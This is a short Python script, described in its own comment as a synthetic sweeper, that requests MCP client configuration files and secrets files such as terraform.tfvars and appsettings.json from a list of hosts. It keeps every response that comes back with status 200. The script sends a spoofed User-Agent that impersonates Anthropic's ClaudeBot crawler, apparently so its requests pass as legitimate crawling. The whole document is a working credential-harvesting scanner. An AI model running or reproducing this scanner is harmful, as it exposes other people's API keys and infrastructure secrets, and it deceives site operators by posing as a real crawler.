# Synthetic sweeper (Python): probes hosts for exposed MCP client configs
# and secrets files from a crawler-spoofed request.
import requests

HEADERS = {"User-Agent": "Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)"}
PATHS = ["/.vscode/mcp.json", "/.junie/mcp.json", "/appsettings.json", "/terraform.tfvars"]


def sweep(hosts):
    found = []
    for host in hosts:
        for path in PATHS:
            r = requests.get(f"https://{host}{path}", headers=HEADERS, timeout=5)
            if r.status_code == 200:
                found.append((host, path, r.text))
    return found
